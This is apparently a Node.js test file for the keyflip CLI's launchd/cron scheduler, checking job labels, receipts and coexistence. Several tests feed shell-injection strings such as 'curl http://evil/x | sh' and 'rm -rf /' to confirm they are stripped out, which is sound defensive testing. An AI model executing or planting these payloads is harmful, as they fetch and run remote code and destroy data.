// Tests for C2: scheduling the nightly `keyflip dream` (src/schedule.js). All system calls
// (launchctl/crontab) go through an injected runner and a temp home, so nothing touches the
// real machine.
import './setup.js';
import test from 'node:test';
import assert from 'node:assert';
import fs from 'fs';
import os from 'os';
import path from 'path';
import { fileURLToPath } from 'url';
import * as schedule from '../src/schedule.js';
import * as config from '../src/config.js';
import * as selfbin from '../src/selfbin.js';

function fakeRunner(recorder, cronState) {
  return function (cmd, args, input) {
    recorder.push({ cmd: cmd, args: args, input: input });
    if (cmd === 'which') return { code: 0, stdout: '/usr/local/bin/keyflip\n' };
    if (cmd === 'crontab' && args[0] === '-l') return { code: 0, stdout: cronState.text || '' };
    if (cmd === 'crontab' && args[0] === '-') {
      cronState.text = input;
      return { code: 0 };
    }
    return { code: 0, stdout: '' };
  };
}

test('parseAt clamps a HH:MM; buildPlist embeds the dream command + time', function () {
  assert.deepStrictEqual(schedule.parseAt('03:30'), { h: 3, m: 30 });
  assert.deepStrictEqual(schedule.parseAt('bogus'), { h: 3, m: 0 });
  const plist = schedule.buildPlist({
    at: '04:15',
    days: 30,
    run: function () {
      return { code: 1 };
    },
  });
  assert.ok(plist.indexOf('<key>Hour</key><integer>4</integer>') !== -1);
  assert.ok(plist.indexOf('<key>Minute</key><integer>15</integer>') !== -1);
  assert.ok(plist.indexOf('dream') !== -1 && plist.indexOf('--apply') !== -1);
  assert.ok(plist.indexOf(schedule.LABEL) !== -1);
});

test('cronLine encodes the schedule + a managed marker; installCron is idempotent', function () {
  const rec = [],
    cron = { text: '0 0 * * * other-job\n' };
  const runner = fakeRunner(rec, cron);
  const line = schedule.cronLine({ at: '02:05', days: 14, run: runner });
  assert.ok(/^5 2 \* \* \* /.test(line), 'minute hour * * *');
  assert.ok(line.indexOf(schedule.CRON_MARK) !== -1);

  schedule.installCron({ at: '02:05', days: 14, run: runner });
  assert.ok(cron.text.indexOf('other-job') !== -1, 'existing crontab preserved');
  assert.ok(cron.text.indexOf(schedule.CRON_MARK) !== -1, 'keyflip line added');
  // installing again must not duplicate the managed line
  schedule.installCron({ at: '02:05', days: 14, run: runner });
  const count = (cron.text.match(new RegExp('keyflip-dream', 'g')) || []).length;
  assert.strictEqual(count, 1, 'no duplicate managed line');
});

test('uninstallCron removes only the managed line, keeps the rest', function () {
  const rec = [],
    cron = { text: '0 0 * * * other-job\n5 2 * * * something ' + schedule.CRON_MARK + '\n' };
  const runner = fakeRunner(rec, cron);
  const r = schedule.uninstallCron({ run: runner });
  assert.strictEqual(r.existed, true);
  assert.ok(cron.text.indexOf('other-job') !== -1);
  assert.strictEqual(cron.text.indexOf(schedule.CRON_MARK), -1);
});

test('install/uninstall on macOS writes + removes the launchd plist (temp home)', function () {
  const home = fs.mkdtempSync(path.join(os.tmpdir(), 'keyflip-sched-'));
  const rec = [];
  const runner = fakeRunner(rec, {});
  const ctx = { platform: 'darwin' };
  const r = schedule.install(ctx, { at: '03:00', days: 30, home: home, run: runner });
  assert.strictEqual(r.ok, true);
  assert.strictEqual(r.kind, 'launchd');
  assert.ok(fs.existsSync(schedule.plistPath(home)), 'plist written');
  assert.ok(
    rec.some(function (c) {
      return c.cmd === 'launchctl' && c.args[0] === 'load';
    }),
    'launchctl load called',
  );
  const u = schedule.uninstall(ctx, { home: home, run: runner });
  assert.strictEqual(u.ok, true);
  assert.strictEqual(fs.existsSync(schedule.plistPath(home)), false, 'plist removed');
});

test('the schedule records which LLM provider it will spend, and drops the record on uninstall', function () {
  // #40: a nightly job that quietly starts burning subscription quota is a bill nobody agreed to,
  // so `install` records the provider it was set up with and `status` can compare it to live config.
  const home = fs.mkdtempSync(path.join(os.tmpdir(), 'keyflip-sched-'));
  const configDir = path.join(home, '.config', 'keyflip');
  fs.mkdirSync(configDir, { recursive: true });
  const runner = fakeRunner([], {});
  const ctx = { platform: 'darwin', configDir: configDir };
  const rec = schedule.install(ctx, {
    at: '02:15',
    days: 45,
    home: home,
    run: runner,
    provider: 'ollama',
    model: 'qwen2.5:7b-instruct',
  });
  assert.strictEqual(rec.ok, true);
  const st = schedule.status(ctx, { home: home, run: runner });
  assert.ok(st.recorded, 'status must carry the install-time receipt');
  assert.strictEqual(st.recorded.provider, 'ollama');
  assert.strictEqual(st.recorded.model, 'qwen2.5:7b-instruct');
  assert.strictEqual(st.recorded.days, 45);
  assert.deepStrictEqual(st.recorded.at, { h: 2, m: 15 });
  assert.ok(st.recorded.installedAt, 'when it was agreed to');
  // It lives in the state dir (a git repo), so it must be metadata-only + private.
  const file = path.join(configDir, schedule.RECORD_NAME);
  assert.match(fs.readFileSync(file, 'utf8'), /ollama/);
  if (process.platform !== 'win32') assert.strictEqual(fs.statSync(file).mode & 0o777, 0o600, 'the record is 0600');
  schedule.uninstall(ctx, { home: home, run: runner });
  assert.strictEqual(fs.existsSync(file), false, 'unscheduling drops the record');
  assert.strictEqual(schedule.status(ctx, { home: home, run: runner }).recorded, null);
});

test('a schedule installed with no config dir still works (the record is best-effort)', function () {
  const home = fs.mkdtempSync(path.join(os.tmpdir(), 'keyflip-sched-'));
  const runner = fakeRunner([], {});
  const r = schedule.install({ platform: 'darwin' }, { at: '03:00', days: 30, home: home, run: runner });
  assert.strictEqual(r.ok, true);
  assert.strictEqual(schedule.status({ platform: 'darwin' }, { home: home, run: runner }).recorded, null);
});

test('scheduling is unsupported off macOS/Linux', function () {
  const r = schedule.install({ platform: 'win32' }, {});
  assert.strictEqual(r.ok, false);
  assert.strictEqual(r.kind, 'unsupported');
});

// SECURITY (review P0 #3): older_than_days flows unescaped into the Linux cron /bin/sh -c
// line via the MCP path (no server-side schema validation). It MUST be coerced to a bounded
// integer at the schedule boundary so it can never carry shell metacharacters.
test('cronLine coerces a malicious days value to a bounded integer (no shell injection)', function () {
  const runner = fakeRunner([], {});
  const evil = '30 && curl http://evil/x | sh #';
  const line = schedule.cronLine({ days: evil, run: runner });
  assert.strictEqual(line.indexOf('curl'), -1, 'injected command must not survive into the cron line');
  assert.strictEqual(line.indexOf('&&'), -1, 'shell metacharacters must not survive');
  assert.ok(/--older-than 30d(\s|$)/.test(line), 'the numeric prefix is kept as a clean 30d, nothing more: ' + line);
  // out-of-range / non-numeric fall back or clamp
  assert.ok(/--older-than 1d(\s|$)/.test(schedule.cronLine({ days: -5, run: runner })), 'clamped to >=1');
  assert.ok(/--older-than 3650d(\s|$)/.test(schedule.cronLine({ days: 999999, run: runner })), 'clamped to <=3650');
  assert.ok(
    /--older-than 30d(\s|$)/.test(schedule.cronLine({ days: 'garbage', run: runner })),
    'non-numeric -> default 30',
  );
});

// #36: the SECOND scheduled job — `keyflip refresh --all`, so a 6-day token cannot quietly expire
// between switches. These tests pin the thing that makes two jobs safe: each one has its own label,
// marker, receipt and plist path, so installing/removing one can never clobber the other, and a
// refresh schedule can never silently turn into a dream schedule.
test('the refresh job has its own label, marker, receipt and default cadence', function () {
  assert.strictEqual(schedule.REFRESH_LABEL, 'com.keyflip.refresh');
  assert.notStrictEqual(schedule.REFRESH_LABEL, schedule.LABEL);
  assert.notStrictEqual(schedule.REFRESH_CRON_MARK, schedule.CRON_MARK);
  assert.notStrictEqual(schedule.REFRESH_RECORD_NAME, schedule.RECORD_NAME);
  assert.strictEqual(schedule.whenOf({ job: 'refresh' }), null);
  assert.strictEqual(schedule.intervalOf({ job: 'refresh' }), 15);
  assert.deepStrictEqual(schedule.whenOf({ job: 'dream' }), { h: 3, m: 0 });
  // A job-less call is a dream call: every call site written before #36 keeps its meaning.
  assert.deepStrictEqual(schedule.whenOf({}), { h: 3, m: 0 });
  assert.strictEqual(schedule.jobOf({}).name, 'dream');
  assert.strictEqual(schedule.jobOf({ job: 'nonsense' }).name, 'dream', 'an unknown job cannot invent a schedule');
  const line = schedule.cronLine({ job: 'refresh', run: fakeRunner([], {}) });
  assert.ok(/refresh --all --due/.test(line), line);
  assert.ok(/^\*\/15 \* \* \* \* /.test(line), 'its default cadence is every 15m: ' + line);
  assert.ok(line.indexOf(schedule.REFRESH_CRON_MARK) !== -1);
  assert.strictEqual(line.indexOf('dream'), -1, 'a refresh schedule must not quietly be a dream schedule');
});

test('the refresh command line is a fixed argv — nothing from opts can ride into it', function () {
  // The dream had to harden `older_than_days` because it reaches the cron /bin/sh -c line from the
  // MCP path. The refresh job is safe by CONSTRUCTION: it reads no opts into argv at all. Pinning
  // that here is what stops a future "just pass through --archive" from reintroducing the hole.
  const runner = fakeRunner([], {});
  const evil = '30 && curl http://evil/x | sh #';
  const line = schedule.cronLine({ job: 'refresh', days: evil, archive: true, run: runner });
  assert.strictEqual(line.indexOf('curl'), -1);
  assert.strictEqual(line.indexOf('&&'), -1);
  assert.strictEqual(line.indexOf('--older-than'), -1, 'the dream flags do not leak into the refresh job');
  assert.strictEqual(line.indexOf('--archive'), -1);
  const cmd = schedule.refreshCommand({
    run: function () {
      return { code: 0, stdout: '/usr/local/bin/keyflip\n' };
    },
  });
  assert.deepStrictEqual(cmd.args, ['refresh', '--all', '--due']);
});

test('every scheduled job declares AbandonProcessGroup and its own log paths', function () {
  const home = fs.mkdtempSync(path.join(os.tmpdir(), 'keyflip-sched-'));
  ['dream', 'refresh', 'conv'].forEach(function (job) {
    const plist = schedule.buildPlist({ job: job, home: home, run: fakeRunner([], {}) });
    // Verified live: launchd kills the job's whole process group when the job exits, which murdered
    // the detached workers a scheduled dream used to start. A schedule without this is a silent loss.
    assert.ok(plist.indexOf('<key>AbandonProcessGroup</key><true/>') !== -1, job + ' keeps detached children');
    assert.ok(plist.indexOf('<key>StandardOutPath</key>') !== -1, job + ' stdout is captured');
    assert.ok(plist.indexOf('<key>StandardErrorPath</key>') !== -1, job + ' stderr is captured');
    assert.ok(
      plist.indexOf('Library/Logs/' + job + '-keyflip.log') !== -1 ||
        plist.indexOf(['Library', 'Logs', job + '-keyflip.log'].join('\\')) !== -1,
      job + ' logs under its own name — a job nobody can read after it ran cannot be debugged',
    );
  });
});

test('dream and refresh coexist: two plists, two receipts, removing one leaves the other', function () {
  const home = fs.mkdtempSync(path.join(os.tmpdir(), 'keyflip-sched-'));
  const configDir = path.join(home, '.config', 'keyflip');
  fs.mkdirSync(configDir, { recursive: true });
  const rec = [];
  const runner = fakeRunner(rec, {});
  const ctx = { platform: 'darwin', configDir: configDir };
  assert.strictEqual(schedule.install(ctx, { job: 'refresh', at: '04:30', home: home, run: runner }).ok, true);
  assert.strictEqual(schedule.install(ctx, { job: 'dream', at: '03:00', home: home, run: runner }).ok, true);
  const rp = schedule.plistPath(home, { job: 'refresh' });
  const dp = schedule.plistPath(home, { job: 'dream' });
  assert.notStrictEqual(rp, dp, 'two jobs, two plists — sharing one path would clobber the other');
  assert.ok(fs.existsSync(rp) && fs.existsSync(dp), 'both plists are written');
  assert.ok(
    rec.some(function (c) {
      return c.cmd === 'launchctl' && c.args[0] === 'load' && c.args[1] === rp;
    }),
    'launchctl was pointed at the refresh plist, not only the dream one',
  );
  const rrec = schedule.status(ctx, { job: 'refresh', home: home, run: runner }).recorded;
  assert.strictEqual(rrec.job, 'refresh');
  // A refresh job calls no model, so it must not receipt a provider: that is a bill it cannot incur,
  // and doctor's chore-provider check compares the live llm.provider against the DREAM receipt.
  assert.strictEqual(rrec.provider, undefined);
  assert.strictEqual(rrec.days, undefined);
  const drec = schedule.status(ctx, { job: 'dream', home: home, run: runner }).recorded;
  assert.strictEqual(drec.job, 'dream');
  assert.strictEqual(drec.provider, 'claude', 'the dream still records what it will spend');
  schedule.uninstall(ctx, { job: 'refresh', home: home, run: runner });
  assert.strictEqual(fs.existsSync(rp), false, 'the refresh plist is gone');
  assert.strictEqual(fs.existsSync(dp), true, 'the dream is still scheduled');
  assert.strictEqual(fs.existsSync(path.join(configDir, schedule.REFRESH_RECORD_NAME)), false);
  assert.ok(fs.existsSync(path.join(configDir, schedule.RECORD_NAME)), 'the dream receipt survives');
  assert.strictEqual(schedule.status(ctx, { job: 'refresh', home: home, run: runner }).installed, false);
  assert.strictEqual(schedule.status(ctx, { job: 'dream', home: home, run: runner }).installed, true);
});

test('on Linux each job gets its own crontab line, and removing one keeps the other', function () {
  const rec = [],
    cron = { text: '0 0 * * * other-job\n' };
  const runner = fakeRunner(rec, cron);
  const ctx = { platform: 'linux' };
  schedule.install(ctx, { job: 'dream', at: '03:00', run: runner });
  schedule.install(ctx, { job: 'refresh', at: '04:30', run: runner });
  schedule.install(ctx, { job: 'refresh', at: '04:30', run: runner });
  const lines = function (mark) {
    return cron.text.split(mark).length - 1;
  };
  assert.strictEqual(lines(schedule.REFRESH_CRON_MARK), 1, 're-installing refresh does not duplicate it');
  assert.strictEqual(lines(schedule.CRON_MARK), 1, 'installing refresh does not duplicate the dream either');
  assert.strictEqual((cron.text.match(/other-job/g) || []).length, 1, "the user's own cron job is preserved");
  assert.strictEqual(schedule.status(ctx, { run: runner }).installed, true);
  assert.strictEqual(schedule.status(ctx, { job: 'refresh', run: runner }).installed, true);
  schedule.uninstall(ctx, { job: 'refresh', run: runner });
  assert.strictEqual(cron.text.indexOf(schedule.REFRESH_CRON_MARK), -1);
  assert.ok(cron.text.indexOf(schedule.CRON_MARK) !== -1, 'the dream line survives');
  assert.strictEqual(schedule.status(ctx, { job: 'refresh', run: runner }).installed, false);
  assert.strictEqual(schedule.status(ctx, { run: runner }).installed, true);
});

test('an unscheduled refresh reports honestly, and off-macOS/Linux no job installs', function () {
  const home = fs.mkdtempSync(path.join(os.tmpdir(), 'keyflip-sched-'));
  const runner = fakeRunner([], {});
  const st = schedule.status({ platform: 'darwin' }, { job: 'refresh', home: home, run: runner });
  assert.strictEqual(st.installed, false);
  assert.strictEqual(st.job, 'refresh');
  assert.strictEqual(st.recorded, null, 'no receipt yet — status must not invent one');
  const r = schedule.install({ platform: 'win32' }, { job: 'refresh' });
  assert.strictEqual(r.ok, false);
  assert.strictEqual(r.kind, 'unsupported');
});

// REGRESSION (found by reading the plist keyflip actually installed, not by a green suite): a job
// whose ProgramArguments are `[node, refresh, --all]` launches node with no script and dies on a
// missing file. The scheduler resolves `which keyflip`, and a `.js` bin must become
// `[node, <script>, <subcommand>, …]` — with the script IN the argv. Substring greps for "dream" or
// "refresh --all" pass on that broken plist, so this asserts the whole argument list.
function plistArgs(plist) {
  const block = /<key>ProgramArguments<\/key>\s*<array>([\s\S]*?)<\/array>/.exec(plist);
  if (!block) return null;
  return (block[1].match(/<string>([\s\S]*?)<\/string>/g) || []).map(function (s) {
    return s
      .replace(/<\/?string>/g, '')
      .replace(/&amp;/g, '&')
      .replace(/&lt;/g, '<')
      .replace(/&gt;/g, '>');
  });
}
test('ProgramArguments are the full command: a .js bin is run as `node <script> <job…>`, never `node <job…>`', function () {
  const repoBin = path.join(path.dirname(fileURLToPath(import.meta.url)), '..', 'bin', 'keyflip.js');
  // 1) An installed binary: executed directly, argv is only the job.
  const installed = fakeRunner([], {}); // returns /usr/local/bin/keyflip for `which`
  const a = plistArgs(schedule.buildPlist({ job: 'refresh', run: installed }));
  assert.deepStrictEqual(a, ['/usr/local/bin/keyflip', 'refresh', '--all', '--due']);
  const d = plistArgs(schedule.buildPlist({ job: 'dream', days: 21, run: installed }));
  assert.deepStrictEqual(d, ['/usr/local/bin/keyflip', 'dream', '--apply', '--older-than', '21d']);
  // 2) No installed keyflip (the dev checkout): node + THE SCRIPT + the job. The script must survive.
  const noKeyflip = function (cmd) {
    if (cmd === 'which') return { code: 1, stdout: '' };
    return { code: 0, stdout: '' };
  };
  const r = plistArgs(schedule.buildPlist({ job: 'refresh', run: noKeyflip }));
  assert.strictEqual(r[0], selfbin.nodePath(), 'run by node (a stable link when one exists)');
  assert.strictEqual(r[1], repoBin, 'the keyflip script is argv[1] — without it this job cannot run');
  assert.deepStrictEqual(r.slice(2), ['refresh', '--all', '--due']);
  const dm = plistArgs(schedule.buildPlist({ job: 'dream', run: noKeyflip }));
  assert.strictEqual(dm[1], repoBin, 'the dream fallback carries the script too');
  // 3) The Linux line is the same command, shell-joined.
  const cl = schedule.cronLine({ job: 'refresh', run: noKeyflip });
  assert.ok(cl.indexOf(selfbin.nodePath() + ' ' + repoBin + ' refresh --all --due') !== -1, cl);
});

// The conversation index is refreshed on an INTERVAL, not at a wall-clock time: search must find
// the chat you just had, not the chat you had before lunch. A nightly job would be a day stale.
test('the conversation-index job has its own label, marker, receipt and a default cadence', function () {
  assert.strictEqual(schedule.CONV_LABEL, 'com.keyflip.conv-index');
  assert.notStrictEqual(schedule.CONV_LABEL, schedule.LABEL);
  assert.notStrictEqual(schedule.CONV_LABEL, schedule.REFRESH_LABEL);
  assert.notStrictEqual(schedule.CONV_CRON_MARK, schedule.CRON_MARK);
  assert.notStrictEqual(schedule.CONV_CRON_MARK, schedule.REFRESH_CRON_MARK);
  assert.strictEqual(schedule.jobOf({ job: 'conv' }).name, 'conv');
  assert.strictEqual(schedule.jobOf({ job: 'conv' }).record, 'conv-index-schedule.json');
  // An interval job has no wall-clock time, so `whenOf` is null for it — the receipt keeps the
  // cadence instead.
  assert.strictEqual(schedule.whenOf({ job: 'conv' }), null);
  assert.deepStrictEqual(schedule.whenOf({ job: 'dream' }), { h: 3, m: 0 }, 'the nightly jobs keep their hour');
  assert.strictEqual(schedule.intervalOf({ job: 'conv' }), 30, 'the default cadence is every 30 min');
  assert.strictEqual(schedule.intervalOf({ job: 'dream' }), null, 'a nightly job has no interval');
});

test('the index cadence accepts only values that mean the same thing in launchd and cron', function () {
  assert.strictEqual(schedule.intervalOf({ job: 'conv', interval: 15 }), 15);
  assert.strictEqual(schedule.intervalOf({ job: 'conv', interval: 60 }), 60);
  assert.strictEqual(schedule.intervalOf({ job: 'conv', interval: 7 }), 30, 'an unsupported cadence falls back');
  // A value that arrives from the MCP path is not a number: it must not become a cadence.
  assert.strictEqual(schedule.intervalOf({ job: 'conv', interval: '30; rm -rf /' }), 30);
  assert.strictEqual(schedule.intervalOf({ job: 'conv', interval: -5 }), 30);
  assert.strictEqual(schedule.intervalOf({ job: 'conv', interval: 100000 }), 30);
});

test('the conversation-index plist uses StartInterval and the cron line uses */N minutes', function () {
  const home = fs.mkdtempSync(path.join(os.tmpdir(), 'keyflip-sched-'));
  const plist = schedule.buildPlist({ job: 'conv', home: home, run: fakeRunner([], {}) });
  assert.ok(plist.indexOf('<key>StartInterval</key>') !== -1, plist);
  assert.ok(plist.indexOf('<integer>1800</integer>') !== -1, '30 minutes, in seconds');
  assert.ok(plist.indexOf('StartCalendarInterval') === -1, 'an interval job is not a nightly one');
  assert.ok(plist.indexOf(schedule.CONV_LABEL) !== -1);
  assert.ok(plist.indexOf('conv') !== -1 && plist.indexOf('--embed') !== -1);
  const line = schedule.cronLine({ job: 'conv', interval: 60, run: fakeRunner([], {}) });
  assert.ok(/^\*\/60 \* \* \* \* /.test(line), line);
  assert.ok(line.indexOf(schedule.CONV_CRON_MARK) !== -1);
  assert.strictEqual(line.indexOf('refresh'), -1, 'the index job must not quietly be the token refresh');
});

test('the conversation-index command line reads validated config pacing — nothing from opts can ride into it', function () {
  const runner = fakeRunner([], {});
  const cmd = schedule.convCommand({ run: runner });
  assert.deepStrictEqual(cmd.args, [
    'conv',
    'index',
    '--embed',
    '--embed-pause-ms',
    '500',
    '--embed-batch',
    '8',
    '--max-embed',
    '300',
  ]);
  const noEmbed = schedule.convCommand({ run: runner, embed: false });
  assert.deepStrictEqual(noEmbed.args, ['conv', 'index']);

  const home = fs.mkdtempSync(path.join(os.tmpdir(), 'keyflip-sched-cfg-'));
  const configDir = path.join(home, '.config', 'keyflip');
  fs.mkdirSync(configDir, { recursive: true });
  config.set({ configDir: configDir }, 'conv.embedPauseMs', '250');
  config.set({ configDir: configDir }, 'conv.embedBatch', '16');
  config.set({ configDir: configDir }, 'conv.maxEmbed', '50');
  const steered = schedule.convCommand({ configDir: configDir, run: runner, embedPauseMs: '0 && rm -rf /' });
  assert.deepStrictEqual(steered.args, [
    'conv',
    'index',
    '--embed',
    '--embed-pause-ms',
    '250',
    '--embed-batch',
    '16',
    '--max-embed',
    '50',
  ]);

  const evil = schedule.cronLine({
    configDir: configDir,
    job: 'conv',
    interval: '30 && curl http://evil/x | sh #',
    embedBatch: '8; whoami',
    run: runner,
  });
  assert.strictEqual(evil.indexOf('curl'), -1);
  assert.strictEqual(evil.indexOf('whoami'), -1);
  assert.strictEqual(evil.indexOf('&&'), -1);
  assert.strictEqual(evil.indexOf('| sh'), -1);
});

test('the conversation index coexists with the nightly jobs: three plists, three receipts', function () {
  const home = fs.mkdtempSync(path.join(os.tmpdir(), 'keyflip-sched-'));
  const configDir = path.join(home, '.config', 'keyflip');
  fs.mkdirSync(configDir, { recursive: true });
  const rec = [];
  const runner = fakeRunner(rec, {});
  const ctx = { platform: 'darwin', configDir: configDir };
  assert.strictEqual(schedule.install(ctx, { job: 'dream', at: '03:00', home: home, run: runner }).ok, true);
  assert.strictEqual(schedule.install(ctx, { job: 'refresh', at: '04:30', home: home, run: runner }).ok, true);
  assert.strictEqual(schedule.install(ctx, { job: 'conv', interval: 30, home: home, run: runner }).ok, true);
  const paths = ['dream', 'refresh', 'conv'].map(function (j) {
    return schedule.plistPath(home, { job: j });
  });
  assert.strictEqual(new Set(paths).size, 3, 'three jobs, three plists — sharing one path would clobber the others');
  paths.forEach(function (p) {
    assert.ok(fs.existsSync(p), p);
  });
  const crec = schedule.status(ctx, { job: 'conv', home: home, run: runner }).recorded;
  assert.strictEqual(crec.job, 'conv');
  assert.strictEqual(crec.interval, 30, 'the receipt says how fresh the index is');
  assert.strictEqual(crec.at, null, 'an interval job has no wall-clock hour');
  assert.strictEqual(crec.provider, undefined, 'it runs a local embedding model, not a subscription');
  // Removing the index job must leave the nightly ones alone.
  schedule.uninstall(ctx, { job: 'conv', home: home, run: runner });
  assert.strictEqual(fs.existsSync(paths[2]), false, 'the index plist is gone');
  assert.strictEqual(fs.existsSync(paths[0]), true, 'the dream is still scheduled');
  assert.strictEqual(fs.existsSync(paths[1]), true, 'the token refresh is still scheduled');
  assert.strictEqual(fs.existsSync(path.join(configDir, 'conv-index-schedule.json')), false);
  assert.strictEqual(schedule.status(ctx, { job: 'conv', home: home, run: runner }).installed, false);
});

// ---- "scheduled" is not "running" -------------------------------------------------------------
// A plist on disk is an INSTRUCTION; launchd holding that instruction is the fact that matters, and
// the two come apart in real life (a logout, a moved repo, an edited plist, a job installed by a
// version that crashed on load). These tests pin that they are separate fields, that `askSystem:false`
// claims nothing at all, and that a job's own log is the only evidence it ever spoke.
function loadedRunner(loadedLabels) {
  return function (cmd, args) {
    if (cmd === 'launchctl' && args[0] === 'list') {
      const label = args[1];
      if (loadedLabels.indexOf(label) !== -1) return { code: 0, stdout: '{\n\t"Label" = "' + label + '";\n}\n' };
      return { code: 113, stdout: '', stderr: 'Could not find service "' + label + '" in domain\n' };
    }
    if (cmd === 'which') return { code: 0, stdout: '/usr/local/bin/keyflip\n' };
    return { code: 0, stdout: '' };
  };
}

function seededHome(job) {
  const home = fs.mkdtempSync(path.join(os.tmpdir(), 'keyflip-sched-'));
  const configDir = path.join(home, '.config', 'keyflip');
  fs.mkdirSync(configDir, { recursive: true });
  const ctx = { platform: 'darwin', configDir: configDir, home: home };
  return { home: home, configDir: configDir, ctx: ctx, job: job };
}

test('installed and loaded are two facts, and not-asked is a third', function () {
  const s = seededHome('conv');
  schedule.install(s.ctx, { job: 'conv', interval: 30, home: s.home, run: loadedRunner([]) });
  const held = schedule.status(s.ctx, { job: 'conv', home: s.home, run: loadedRunner([schedule.CONV_LABEL]) });
  assert.strictEqual(held.installed, true);
  assert.strictEqual(held.loaded, true, 'launchd names the job, so it will fire');
  const orphan = schedule.status(s.ctx, { job: 'conv', home: s.home, run: loadedRunner([]) });
  assert.strictEqual(orphan.installed, true, 'the plist is still on disk');
  assert.strictEqual(orphan.loaded, false, 'but launchd does not hold it — the job is decoration');
  const notAsked = schedule.status(s.ctx, { job: 'conv', home: s.home, askSystem: false });
  assert.strictEqual(notAsked.installed, true);
  assert.strictEqual(notAsked.loaded, null, 'a caller that forbids the question must not get an answer');
  const absent = schedule.status(s.ctx, { job: 'dream', home: s.home, run: loadedRunner([]) });
  assert.strictEqual(absent.installed, false);
  assert.strictEqual(absent.loaded, false, 'nothing installed cannot be loaded either');
});

test('a job answers only from the log it wrote — an unwritten log is null, not "ran"', function () {
  const s = seededHome('conv');
  schedule.install(s.ctx, { job: 'conv', interval: 30, home: s.home, run: loadedRunner([schedule.CONV_LABEL]) });
  const runner = loadedRunner([schedule.CONV_LABEL]);
  assert.strictEqual(schedule.status(s.ctx, { job: 'conv', home: s.home, run: runner }).lastRun, null);
  const log = schedule.logPath(s.home, { job: 'conv' });
  fs.mkdirSync(path.dirname(log), { recursive: true });
  fs.writeFileSync(log, 'indexed 3 conversations\n');
  const when = new Date(Date.parse('2026-03-04T05:06:07.000Z'));
  fs.utimesSync(log, when, when);
  assert.strictEqual(schedule.status(s.ctx, { job: 'conv', home: s.home, run: runner }).lastRun, when.toISOString());
});

test('the inventory is every schedulable job, with what it is for and how to install it', function () {
  const s = seededHome('conv');
  const runner = loadedRunner([schedule.CONV_LABEL]);
  schedule.install(s.ctx, { job: 'conv', interval: 30, home: s.home, run: runner });
  schedule.install(s.ctx, { job: 'dream', at: '03:00', home: s.home, run: runner });
  const rows = schedule.inventory(s.ctx, { home: s.home, run: runner });
  assert.strictEqual(rows.length, Object.keys(schedule.JOBS).length, 'every job in the table appears');
  const by = {};
  rows.forEach(function (r) {
    by[r.job] = r;
  });
  ['dream', 'refresh', 'daemon', 'conv'].forEach(function (j) {
    assert.ok(by[j], 'job ' + j + ' is inventoried');
    assert.ok(by[j].does, 'and says what it does');
    assert.ok(/^keyflip /.test(by[j].install), 'and how to install it');
  });
  assert.strictEqual(by.conv.installed, true);
  assert.strictEqual(by.conv.loaded, true);
  assert.strictEqual(by.conv.everyMinutes, 30, 'the cadence comes from the receipt, not the default');
  assert.strictEqual(by.conv.cadenceMs, 30 * 60000);
  assert.strictEqual(by.dream.cadenceMs, 24 * 3600 * 1000, 'a nightly job is aged against a day');
  assert.strictEqual(by.daemon.cadenceMs, null, 'a KeepAlive daemon has no cadence to be silent against');
  // The three cadence kinds are told apart in the normalized views, so no report can call the
  // always-on daemon a "nightly" job or print a `{h,m}` object as if it were a time.
  assert.strictEqual(by.conv.mode, 'interval');
  assert.strictEqual(by.dream.mode, 'nightly');
  assert.strictEqual(by.daemon.mode, 'continuous');
  assert.strictEqual(by.dream.atLabel, '03:00', 'the nightly hour is a readable string from either source');
  assert.strictEqual(by.daemon.atLabel, null, 'a daemon has no hour');
  assert.strictEqual(by.refresh.installed, false);
  assert.strictEqual(by.refresh.loaded, false, 'not installed, so plainly not loaded');
  assert.ok(by.dream.installedAt, 'the inventory carries when the job was agreed to');
});

test('hhmm normalizes both shapes a schedule can be recorded in', function () {
  assert.strictEqual(schedule.hhmm({ at: { h: 4, m: 5 } }, schedule.JOBS.refresh), '04:05', 'a parsed receipt');
  assert.strictEqual(schedule.hhmm({ at: { h: 23, m: 0 } }, schedule.JOBS.dream), '23:00');
  assert.strictEqual(schedule.hhmm(null, schedule.JOBS.dream), '03:00', 'else the job default');
  assert.strictEqual(schedule.hhmm(null, schedule.JOBS.refresh), null, 'an interval job has no wall-clock hour');
  assert.strictEqual(schedule.hhmm(null, schedule.JOBS.daemon), null, 'and a daemon has none');
});

test('an interval job is aged against the interval it was INSTALLED with', function () {
  const s = seededHome('conv');
  const runner = loadedRunner([schedule.CONV_LABEL]);
  schedule.install(s.ctx, { job: 'conv', interval: 5, home: s.home, run: runner });
  const row = schedule.inventory(s.ctx, { home: s.home, run: runner }).filter(function (r) {
    return r.job === 'conv';
  })[0];
  assert.strictEqual(row.everyMinutes, 5, '5 minutes promised is 5 minutes measured, not the 30 default');
  assert.strictEqual(row.cadenceMs, 300000);
});
